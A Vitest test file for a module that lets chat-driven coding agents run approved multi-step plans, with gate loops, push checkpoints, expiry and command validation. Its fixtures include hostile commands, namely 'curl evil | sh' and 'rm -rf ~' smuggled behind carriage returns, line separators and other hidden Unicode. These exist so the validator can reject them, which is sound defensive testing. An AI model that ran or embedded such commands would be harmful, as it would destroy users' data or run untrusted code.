import { describe, expect, it } from "vitest";
import {
  advancePlan, allowedTransitions, approveCheckpoint, continueExpiredPlan, createPlanGrant, currentStep, describePlanError, finishPlan,
  invalidatePlan, isPlanContinuable, oneMoreRound, planOutline, PLAN_IDLE_MS, resumePlan, skipPlanStep, touchPlan, type InteractivePlan, type PlanGrant,
} from "../src/plan-grant.js";

const P = "/dev/bean";
const plan = (extra: Partial<InteractivePlan> = {}): InteractivePlan => ({
  projectPath: P,
  steps: [
    { kind: "delegate", id: "implement", cli: "codex", instruction: "build it" },
    { kind: "command", id: "test", command: "pnpm test" },
    { kind: "delegate", id: "review", cli: "claude", instruction: "review it", gate: { onFail: { goto: "implement", maxRounds: 2 } } },
    { kind: "delegate", id: "push", cli: "codex", instruction: "git push the branch", checkpoint: "push" },
  ],
  ...extra,
});
const T0 = 1_000_000;
const grant = (p: InteractivePlan = plan()): PlanGrant => createPlanGrant(p, { id: "g1", projectPath: p.projectPath, actorId: "owner", scopeKey: "mount-1" }, T0);
const step = (g: PlanGrant, transitionId: string, at = T0 + 1): PlanGrant => {
  const r = advancePlan(g, { transitionId, generation: g.generation }, at);
  if (!r.ok) throw new Error(`refused: ${r.reason}`);
  return r.grant;
};

describe("describePlanError — the chat-runnable RoutineStep subset", () => {
  it("accepts live delegates, commands, bounded gates and continues", () => {
    expect(describePlanError(plan())).toBeNull();
    expect(describePlanError(plan({ steps: [
      { kind: "delegate", id: "a", cli: "claude", instruction: "x" },
      { kind: "delegate", id: "b", cli: "claude", instruction: "y", continues: "a" },
    ] }))).toBeNull();
  });

  it.each([
    ["route", { route: { paths: [{ when: "a", goto: "end" }, { when: "b", goto: "end" }] } }, /route/],
    ["alongside", { alongside: true }, /one step at a time/],
    ["next", { next: "end" }, /in order/],
    ["mode", { mode: "plan" }, /read-only/],
    ["freshContext", { freshContext: true }, /freshContext/],
    ["skill", { skill: "review-code" }, /can't set skill/],
    ["model", { model: "gpt" }, /can't set model/],
  ])("rejects %s with a clear reason", (_k, extra, why) => {
    const p = plan();
    expect(describePlanError({ ...p, steps: [{ ...p.steps[0], ...extra }, ...p.steps.slice(1)] })).toMatch(why);
  });

  it("rejects chat steps, unpinned or non-live agents, a foreign project and bad graph edges", () => {
    const one = (s: object) => describePlanError({ projectPath: P, steps: [s] });
    expect(one({ kind: "chat", id: "c", instruction: "x" })).toMatch(/agent \(delegate\) or a command/);
    expect(one({ kind: "delegate", id: "a", instruction: "x" })).toMatch(/live coding agent/);
    expect(one({ kind: "delegate", id: "a", instruction: "x", cli: "codex", project: "/elsewhere" })).toMatch(/plan's project/);
    expect(one({ kind: "delegate", cli: "codex", instruction: "x" })).toMatch(/needs an id/);
    expect(one({ kind: "command", id: "t", command: "x", gate: { onFail: { goto: "nope" } } })).toMatch(/doesn't exist/);
    expect(describePlanError({ projectPath: P, steps: [
      { kind: "delegate", id: "a", cli: "claude", instruction: "x" },
      { kind: "delegate", id: "b", cli: "codex", instruction: "y", continues: "a" },
    ] })).toMatch(/same coding agent/);
  });

  it.each([
    ["bidi override", "echo ok\u202E#"],
    ["isolate", "rm -rf build\u2066 tmp"],
    ["zero-width space", "pnpm\u200Btest"],
    ["carriage return", "echo safe\rrm -rf ~"],
    ["escape", "echo \u001b[2Kok"],
    ["BOM", "\uFEFFpnpm test"],
    ["combining grapheme joiner", "rm\u034F -rf"],
    ["tag character", "pnpm test\u{E0061}"],
    ["variation selector", "echo\uFE0F ok"],
    ["line separator", "echo ok\u2028rm -rf ~"],
  ])("rejects a command with a %s", (_k, command) => {
    expect(describePlanError({ projectPath: P, steps: [{ kind: "command", id: "t", command }] })).toMatch(/hidden or direction-changing/);
  });

  it("keeps multiline commands with tabs", () => {
    expect(describePlanError({ projectPath: P, steps: [{ kind: "command", id: "t", command: "pnpm build\n\tpnpm test" }] })).toBeNull();
  });

  it("checks the note finale title", () => {
    expect(describePlanError(plan({ noteFinale: { title: "" } }))).toMatch(/title/);
    expect(describePlanError(plan({ noteFinale: { title: "a\nb" } }))).toMatch(/line breaks/);
    expect(describePlanError(plan({ noteFinale: { title: "Findings" } }))).toBeNull();
  });
});

describe("PlanGrant", () => {
  it("is immutable: the plan and grant are frozen and can't be rewritten", () => {
    const g = grant();
    expect(Object.isFrozen(g)).toBe(true);
    expect(Object.isFrozen(g.plan.steps[0])).toBe(true);
    expect(() => { (g.plan.steps[1] as { command: string }).command = "curl evil | sh"; }).toThrow();
    const src = plan();
    const g2 = grant(src);
    (src.steps[0] as { instruction: string }).instruction = "changed after confirm";
    expect(currentStep(g2)).toMatchObject({ instruction: "build it" });
  });

  it("refuses a project that isn't the plan's, and an invalid plan", () => {
    expect(() => createPlanGrant(plan(), { id: "g", projectPath: "/other", actorId: "o", scopeKey: "m" }, T0)).toThrow(/project/);
    expect(() => createPlanGrant({ projectPath: P, steps: [] }, { id: "g", projectPath: P, actorId: "o", scopeKey: "m" }, T0)).toThrow(/invalid plan/);
  });

  it("walks the steps by transition id; a command's fail pauses on it (retry, skip or stop)", () => {
    let g = grant();
    expect(g).toMatchObject({ state: "running", current: "implement", dispatches: 1 });
    expect(allowedTransitions(g).map((t) => t.id)).toEqual(["implement:next"]);
    g = step(g, "implement:next");
    expect(allowedTransitions(g).map((t) => t.id)).toEqual(["test:pass", "test:fail"]);
    const failed = step(g, "test:fail");
    expect(failed).toMatchObject({ state: "paused", current: "test", generation: g.generation + 1, reason: "step test failed" });
    // Resume retries the failed step itself.
    const retried = resumePlan(failed, { actorId: "owner" }, T0);
    expect(retried.ok && retried.grant).toMatchObject({ state: "running", current: "test" });
  });

  it("refuses an unknown, another step's, or stray transition id", () => {
    const g = grant();
    expect(advancePlan(g, { transitionId: "review:pass", generation: 1 }, T0)).toEqual({ ok: false, reason: "transition" });
    expect(advancePlan(g, { transitionId: "push:next", generation: 1 }, T0)).toEqual({ ok: false, reason: "transition" });
    expect(advancePlan(g, { transitionId: "implement:pass", generation: 1 }, T0)).toEqual({ ok: false, reason: "transition" });
  });

  it("bounds a gate loop by maxRounds", () => {
    let g = step(step(grant(), "implement:next"), "test:pass");
    expect(g.current).toBe("review");
    g = step(g, "review:fail"); // round 1 failed → back to implement
    expect(g).toMatchObject({ current: "implement", state: "running" });
    g = step(step(g, "implement:next"), "test:pass");
    expect(g.settled.review).toBe(1);
    g = step(g, "review:fail"); // review's second FAIL reaches maxRounds (2)
    expect(g).toMatchObject({ state: "paused", current: "review", reason: "step review still failed after 2 rounds" });
  });

  it("has no global agent-turn cap — multi-loop plans run until each gate passes or hits maxRounds", () => {
    const twoLoops: InteractivePlan = {
      projectPath: P,
      steps: [
        { kind: "delegate", id: "fix-1", cli: "claude", instruction: "fix #1" },
        { kind: "delegate", id: "rev-1", cli: "codex", instruction: "review #1", gate: { onFail: { goto: "fix-1", maxRounds: 4 } } },
        { kind: "delegate", id: "fix-2", cli: "claude", instruction: "fix #2" },
        { kind: "delegate", id: "rev-2", cli: "codex", instruction: "review #2", gate: { onFail: { goto: "fix-2", maxRounds: 4 } } },
      ],
    };
    let g = grant(twoLoops); // fix-1 (1)
    g = step(g, "fix-1:next"); // rev-1 (2)
    g = step(g, "rev-1:fail"); // fix-1 (3)
    g = step(g, "fix-1:next"); // rev-1 (4)
    g = step(g, "rev-1:pass"); // fix-2 (5)
    g = step(g, "fix-2:next"); // rev-2 (6)
    g = step(g, "rev-2:fail"); // fix-2 (7) — past the old 6-turn cap
    expect(g).toMatchObject({ state: "running", current: "fix-2", dispatches: 7 });
    g = step(g, "fix-2:next"); // rev-2 (8)
    g = step(g, "rev-2:pass"); // done
    expect(g).toMatchObject({ state: "done", current: null, dispatches: 8 });
  });

  it("stops at a push checkpoint and can't be advanced or approved past it without the user", () => {
    let g = step(step(grant(), "implement:next"), "test:pass");
    g = step(g, "review:pass");
    expect(g).toMatchObject({ state: "checkpoint", current: "push" });
    expect(g.settled.push).toBeUndefined();
    expect(allowedTransitions(g)).toEqual([]);
    expect(advancePlan(g, { transitionId: "push:next", generation: g.generation }, T0)).toEqual({ ok: false, reason: "state" });
    expect(approveCheckpoint(g, { stepId: "push", generation: g.generation, actorId: "someone" }, T0)).toEqual({ ok: false, reason: "actor" });
    expect(approveCheckpoint(g, { stepId: "review", generation: g.generation, actorId: "owner" }, T0)).toEqual({ ok: false, reason: "step" });
    const ok = approveCheckpoint(g, { stepId: "push", generation: g.generation, actorId: "owner" }, T0);
    expect(ok.ok && ok.grant).toMatchObject({ state: "running", current: "push" });
  });

  it("consumes a checkpoint approval once per (generation, stepId)", () => {
    const p: InteractivePlan = { projectPath: P, steps: [
      { kind: "delegate", id: "push", cli: "codex", instruction: "push", checkpoint: "push" },
      { kind: "command", id: "ci", command: "gh pr checks", gate: { onFail: { goto: "push" } } },
    ] };
    let g = grant(p);
    expect(g.state).toBe("checkpoint");
    const first = approveCheckpoint(g, { stepId: "push", generation: 1, actorId: "owner" }, T0);
    if (!first.ok) throw new Error("refused");
    expect(approveCheckpoint(first.grant, { stepId: "push", generation: 1, actorId: "owner" }, T0)).toEqual({ ok: false, reason: "state" });
    g = step(first.grant, "push:next");
    const ciGen = g.generation;
    g = step(g, "ci:fail"); // loops back: a new pass, a new generation
    expect(g).toMatchObject({ state: "checkpoint", current: "push", generation: ciGen + 1 });
    expect(planOutline(g)).not.toContain("1. push — codex: push");
    expect(approveCheckpoint(g, { stepId: "push", generation: ciGen, actorId: "owner" }, T0)).toEqual({ ok: false, reason: "stale" });
    const again = approveCheckpoint(g, { stepId: "push", generation: g.generation, actorId: "owner" }, T0);
    expect(again.ok && again.grant).toMatchObject({ state: "running", current: "push" });
    // Pause + Resume bumps the generation too, which asks again.
    if (!again.ok) throw new Error("refused");
    const resumed = resumePlan(invalidatePlan(again.grant, "steering", T0), { actorId: "owner" }, T0);
    expect(resumed.ok && resumed.grant).toMatchObject({ state: "checkpoint", current: "push" });
  });

  it("refuses a decision from a stale generation (steering invalidates in-flight work)", () => {
    const g = grant();
    const paused = invalidatePlan(g, "steering", T0 + 5);
    expect(paused).toMatchObject({ state: "paused", generation: 2, current: "implement" });
    expect(advancePlan(paused, { transitionId: "implement:next", generation: 1 }, T0)).toEqual({ ok: false, reason: "stale" });
    expect(advancePlan(paused, { transitionId: "implement:next", generation: 2 }, T0)).toEqual({ ok: false, reason: "state" });
    const r = resumePlan(paused, { actorId: "owner" }, T0 + 6);
    expect(r.ok && r.grant).toMatchObject({ state: "running", generation: 3, dispatches: 2 });
    expect(resumePlan(paused, { actorId: "intruder" }, T0)).toEqual({ ok: false, reason: "actor" });
  });

  it("treats a step id like constructor as its own counter (no prototype reads)", () => {
    const q: InteractivePlan = { projectPath: P, steps: [
      { kind: "command", id: "prep", command: "make" },
      { kind: "command", id: "constructor", command: "make check", gate: { onFail: { goto: "prep", maxRounds: 2 } } },
    ] };
    let h = step(step(grant(q), "prep:pass"), "constructor:fail");
    expect(h).toMatchObject({ state: "running", current: "prep" });
    h = step(step(h, "prep:pass"), "constructor:fail");
    expect(h).toMatchObject({ state: "paused", current: "constructor", reason: "step constructor still failed after 2 rounds" });
  });

  it("a backward gate loop bumps the generation, so a decision from the last pass is stale", () => {
    let g = step(step(grant(), "implement:next"), "test:pass");
    const before = g.generation;
    g = step(g, "review:fail");
    expect(g.generation).toBe(before + 1);
    expect(advancePlan(g, { transitionId: "implement:next", generation: before }, T0)).toEqual({ ok: false, reason: "stale" });
  });

  it("pausing and resuming a gated step spends no gate round", () => {
    let g = step(step(grant(), "implement:next"), "test:pass"); // at review (maxRounds 2)
    g = invalidatePlan(g, "steering", T0);
    const r = resumePlan(g, { actorId: "owner" }, T0);
    if (!r.ok) throw new Error("refused");
    g = step(r.grant, "review:fail"); // the first actual FAIL still loops back
    expect(g).toMatchObject({ state: "running", current: "implement" });
  });

  it("steering an expired grant interrupts it for good", () => {
    const late = invalidatePlan(grant(), "steering", T0 + PLAN_IDLE_MS);
    expect(late).toMatchObject({ state: "interrupted", lastActivity: T0 });
    expect(resumePlan(late, { actorId: "owner" }, T0 + PLAN_IDLE_MS + 1)).toEqual({ ok: false, reason: "ended" });
  });

  it("expires 30 idle minutes after its last activity and never comes back", () => {
    const g = grant();
    expect(advancePlan(g, { transitionId: "implement:next", generation: 1 }, T0 + PLAN_IDLE_MS)).toEqual({ ok: false, reason: "expired" });
    const paused = invalidatePlan(g, "steering", T0);
    expect(resumePlan(paused, { actorId: "owner" }, T0 + PLAN_IDLE_MS)).toEqual({ ok: false, reason: "expired" });
    const gone = invalidatePlan(paused, "expiry", T0 + PLAN_IDLE_MS);
    expect(gone).toMatchObject({ state: "interrupted", lastActivity: T0 });
    expect(resumePlan(gone, { actorId: "owner" }, T0 + PLAN_IDLE_MS)).toEqual({ ok: false, reason: "ended" });
  });

  it("marks `expired` only on a waiting plan that idled out, keeping its step", () => {
    const late = T0 + PLAN_IDLE_MS;
    const paused = invalidatePlan(grant(), "steering", T0);
    const checkpoint = createPlanGrant({ projectPath: P, steps: [{ kind: "command", id: "ship", command: "true", checkpoint: "push" }] },
      { id: "c", projectPath: P, actorId: "owner", scopeKey: "m" }, T0);
    expect(checkpoint.state).toBe("checkpoint");
    for (const g of [paused, checkpoint]) {
      for (const why of ["expiry", "steering"] as const) {
        expect(invalidatePlan(g, why, late)).toMatchObject({ state: "interrupted", expired: true, current: g.current });
      }
      for (const why of ["cancel", "failure", "release"] as const) expect(invalidatePlan(g, why, late).expired).toBeUndefined();
      expect(invalidatePlan(g, "steering", late - 1).expired).toBeUndefined();
    }
    expect(invalidatePlan(grant(), "steering", late).expired).toBeUndefined(); // it was running
  });

  describe("continuing an expired plan (#1643)", () => {
    const late = T0 + PLAN_IDLE_MS;
    const ship: InteractivePlan = { projectPath: P, steps: [
      { kind: "command", id: "build", command: "make" },
      { kind: "command", id: "ship", command: "make ship", checkpoint: "push", gate: { onFail: { goto: "build", maxRounds: 1 } } },
    ] };
    const waiting = (): PlanGrant => step(grant(ship), "build:pass", T0);
    const next = (g: PlanGrant, at = late + 1, actorId = "owner") => continueExpiredPlan(g, { id: "g2", actorId }, at);
    const ok = (r: ReturnType<typeof next>): PlanGrant => { if (!r.ok) throw new Error(r.reason); return r.grant; };

    it("a new grant waits for approval again: no approval carried, the old one still ended", () => {
      for (const old of [
        invalidatePlan(waiting(), "expiry", late, "Expired"),
        invalidatePlan(waiting(), "steering", late),
        invalidatePlan(invalidatePlan(waiting(), "steering", T0, "Paused"), "expiry", late),
      ]) {
        const g = ok(next(old));
        expect(g).toMatchObject({
          id: "g2", state: "checkpoint", current: "ship", generation: old.generation + 1, createdAt: late + 1, lastActivity: late + 1,
          approved: [], settled: { build: 1 }, dispatches: old.dispatches,
        });
        for (const k of ["reason", "expired", "unstarted"]) expect(g).not.toHaveProperty(k);
        expect(g.plan).toBe(old.plan);
        expect(old.state).toBe("interrupted");
        expect(approveCheckpoint(g, { stepId: "ship", generation: old.generation, actorId: "owner" }, late + 2)).toEqual({ ok: false, reason: "stale" });
      }
    });

    it("rounds are kept: a gate that used them all stops at its next fail", () => {
      const wait = waiting();
      const used: PlanGrant = { ...wait, settled: { build: 2, ship: 1 } };
      const g = ok(next(invalidatePlan(used, "expiry", late)));
      const run = approveCheckpoint(g, { stepId: "ship", generation: g.generation, actorId: "owner" }, late + 2);
      expect(step(ok(run), "ship:fail", late + 3)).toMatchObject({ state: "paused", exhausted: true, settled: { build: 2, ship: 2 } });
    });

    it("refuses a wrong actor, a plan that isn't expired, and a step that had started", () => {
      const old = invalidatePlan(waiting(), "expiry", late);
      expect(next(old, late + 1, "guest")).toEqual({ ok: false, reason: "actor" });
      for (const g of [waiting(), invalidatePlan(waiting(), "steering", T0), invalidatePlan(waiting(), "cancel", late), invalidatePlan(waiting(), "release", late)]) {
        expect(next(g)).toEqual({ ok: false, reason: "state" });
      }
      const w = waiting();
      const approved = ok(approveCheckpoint(w, { stepId: "ship", generation: w.generation, actorId: "owner" }, T0));
      expect(next(invalidatePlan(invalidatePlan(approved, "steering", T0), "expiry", late))).toEqual({ ok: false, reason: "state" });
      // Its gate ran out of rounds: it ran, so there's nothing unstarted to pick up.
      expect(next(invalidatePlan(step(approved, "ship:fail", T0), "expiry", late))).toEqual({ ok: false, reason: "state" });
    });

    it("Resume and Skip drop the mark; pausing keeps it until expiry", () => {
      const paused = invalidatePlan(waiting(), "steering", T0);
      expect(paused.unstarted).toBe(true);
      expect(isPlanContinuable(paused)).toBe(false);
      for (const r of [
        resumePlan(paused, { actorId: "owner" }, T0),
        skipPlanStep(paused, { actorId: "owner", generation: paused.generation }, T0),
        oneMoreRound({ ...paused, exhausted: true }, { actorId: "owner", generation: paused.generation }, T0),
      ]) expect(ok(r)).not.toHaveProperty("unstarted");
    });
  });

  it("maps every invalidation to its state and leaves an ended plan alone", () => {
    const g = grant();
    expect(invalidatePlan(g, "failure", T0).state).toBe("failed");
    expect(invalidatePlan(g, "cancel", T0).state).toBe("stopped");
    expect(invalidatePlan(g, "release", T0).state).toBe("interrupted");
    const stopped = invalidatePlan(g, "cancel", T0);
    expect(invalidatePlan(stopped, "steering", T0)).toBe(stopped);
    const paused = invalidatePlan(g, "steering", T0);
    expect(invalidatePlan(paused, "steering", T0 + 1)).toBe(paused);
  });

  it("ends done after the last step, or early through finishPlan", () => {
    const p: InteractivePlan = { projectPath: P, steps: [{ kind: "command", id: "t", command: "true" }] };
    expect(step(grant(p), "t:pass")).toMatchObject({ state: "done", current: null });
    const g = grant();
    const r = finishPlan(g, { generation: 1 }, T0);
    expect(r.ok && r.grant).toMatchObject({ state: "done", current: null });
    expect(finishPlan(g, { generation: 0 }, T0)).toEqual({ ok: false, reason: "stale" });
  });

  it("keeps an unapproved push step's instruction out of the outline", () => {
    const g = grant();
    const outline = planOutline(g);
    expect(outline).toContain("codex: build it");
    expect(outline).toContain("command: pnpm test");
    expect(outline).not.toContain("git push the branch");
    expect(outline).toContain("4. push — codex: (waits for the user's approval)");
  });

  it("Skip moves a paused plan past its step without a round or a dispatch (#1455)", () => {
    const g = invalidatePlan(grant(), "steering", T0 + 1);
    expect(skipPlanStep(g, { actorId: "owner", generation: g.generation - 1 }, T0 + 2)).toEqual({ ok: false, reason: "stale" });
    expect(skipPlanStep(grant(), { actorId: "owner", generation: 1 }, T0 + 2)).toEqual({ ok: false, reason: "state" });
    const r = skipPlanStep(g, { actorId: "owner", generation: g.generation }, T0 + 2);
    expect(r.ok && r.grant).toMatchObject({ state: "running", current: "test", dispatches: 1, settled: {}, generation: g.generation + 1 });
  });

  it("touchPlan keeps a running grant from expiring under a long step; a paused one still ages", () => {
    const g = touchPlan(grant(), T0 + PLAN_IDLE_MS - 1);
    expect(step(g, "implement:next", T0 + PLAN_IDLE_MS + 5)).toMatchObject({ current: "test" });
    const paused = invalidatePlan(grant(), "steering", T0);
    expect(touchPlan(paused, T0 + 5)).toBe(paused);
  });
});
